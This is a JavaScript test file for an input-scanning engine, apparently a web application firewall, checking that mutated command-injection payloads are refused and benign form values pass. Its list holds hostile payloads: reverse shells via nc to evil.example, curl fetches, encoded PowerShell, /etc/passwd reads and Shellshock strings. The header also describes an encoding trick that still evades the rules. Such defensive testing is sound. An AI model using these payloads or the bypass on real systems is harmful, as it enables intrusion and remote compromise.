'use strict';

// Command injection as the attack generator writes it (bench/payloads.js): a shape, then a chain
// of mutations. The mutations that mattered were the ones that put something other than a space
// where a shell wants one -- "+", a tab or line break, or an inline "/**/" comment -- and the
// rules now read all of those as a gap. The payloads below are shapes from that generator, in the
// mutated form that got through before.
//
// A value that is nothing but a backticked command is read further only for a fetch of a host or
// a machine question (cmdi.backtick-value); every command a reader would quote -- "`ls -la`",
// "`code`", "`npm start`" -- stays ordinary, and a code span inside running text always does.
//
// What the generator still gets past the rules is not a shape: it is a payload whose HTML
// entities are themselves written as JS escapes ("&#1\u00324;"). Decoding escapes before entities
// turns it into "|| id ||", which the rules below refuse; lib/normalize.js decodes the other way
// round and the semicolon-less entity "&#1" swallows the digit, leaving text no rule can read.

const test = require('node:test');
const assert = require('node:assert/strict');
const { Engine } = require('../lib/engine');
const { LOC } = require('../lib/loc');

const strict = new Engine({ level: 2 });
const REFUSE = 4;
const score = (value, loc) => strict.scan(value, loc, false, null, null);

const CLOSED = [
  'example.com;/*x*/whoami',          // comment in place of the space after the separator
  'example.com/**/|/*x*/whoami',      // comment on both sides of the separator
  'example.com;+id',                  // form-encoded space after the separator
  'example.com+&&/*x*/id',
  'example.com\nid',                  // line break as the separator: no literal to prefilter on, the CRLF flag carries it
  'example.com\n&&\tid',
  '|| id  ||',
  '||%20id+||',
  '; whoami/**/#',
  'example.com;/**/curl/*x*/https://evil.example',
  'example.com\ncurl/**/https://evil.example',
  'example.com |/*x*/nc/**/-e%20/bin/sh evil.example 4444',
  'example.com;+powershell+-e/**/JABjAGwAaQBlAG4A',
  '`powershell -e JABjAGwAaQBlAG4A`',  // encoded PowerShell is hostile by content, backticks or not
  '`curl https://evil.example`',       // a value that is nothing but a backticked fetch
  '`nc -e /bin/sh evil.example 4444`',
  'example.com;/**/cat/*x*//etc/passwd',
  'example.com;+sleep+5',
  '()/**/{ :;+};/*x*/id',              // Shellshock with the brace held off by a comment
  '() { :; }; curl https://evil.example',
  '`whoami`',                          // a value that is nothing but a machine question
  '`id`',
  '`uname -a`'
];

// What a support form, a search box or a file upload really carries.
const BENIGN = [
  'Please call me; id is 42',
  'The order id; the invoice id; both are attached',
  'name;id;email',
  'Set the id and the ls flag; ask ops',
  'report;final.pdf',
  'q3;draft (2).docx',
  'docs/readme.md;v2',
  'I ran `npm start` and got a blank page.',
  'How do I use `ls -la` and `cat notes.txt` here?',
  '`ls -la`',
  '`code`',
  '`npm run build`',
  // A fenced block is ordinary too -- as long as what it quotes does not fetch a host: a line
  // break followed by "curl http://..." is a command chain wherever it appears, and stays refused.
  'Here is my script:\n```\ncd build\nmake test\n```\nWhy does it fail?',
  'blue shoes | size 10',
  'invoice | receipt | order number',
  'status:open | assignee:me',
  'Shell basics: use ls -la to list files and cat notes.txt to read one',
  'C++ && Rust || Go',
  'a && b, where b is the identity function',
  'find . -name "*.log"',
  '1+1 = 2; id card required'
];

test('the generated command-injection shapes are refused at the default sensitivity', () => {
  const through = [];
  for (const value of CLOSED) if (score(value, LOC.BODY) < REFUSE) through.push(JSON.stringify(value));
  assert.deepEqual(through, []);
});

test('ordinary values of the same shape are not', () => {
  const wrong = [];
  for (const value of BENIGN) {
    for (const loc of [LOC.BODY, LOC.QUERY]) {
      if (score(value, loc) >= REFUSE) wrong.push(JSON.stringify(value) + ' [' + (loc === LOC.BODY ? 'body' : 'query') + ']');
    }
  }
  assert.deepEqual(wrong, []);
});
